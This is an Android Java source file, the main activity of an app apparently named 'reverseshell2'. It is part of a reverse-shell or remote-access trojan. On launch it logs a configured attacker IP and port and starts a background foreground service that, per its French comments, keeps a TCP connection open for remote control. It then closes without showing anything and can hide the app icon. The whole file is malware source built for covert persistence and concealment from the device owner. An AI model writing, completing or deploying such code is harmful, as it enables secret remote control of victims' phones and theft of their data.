package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.os.PowerManager;
import android.util.Log;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";
    private PowerManager.WakeLock mWakeLock = null;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);
//        new functions(activity).overlayChecker(context);
//        final PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
//        mWakeLock = pm.newWakeLock(PowerManager.SCREEN_DIM_WAKE_LOCK, TAG);
//        mWakeLock.acquire();

        // Lancement du service qui mantiene la connexion TCP en arrière-plan (headless).
        // Le service demarre un TcpClient qui gere le handshake + protocole multi-client.
        Intent serviceIntent = new Intent(context, mainService.class);
        ContextCompat.startForegroundService(context, serviceIntent);

        finish();
        overridePendingTransition(0, 0);
        if (config.icon) {
            new functions(activity).hideAppIcon(context);
        }
    }
}
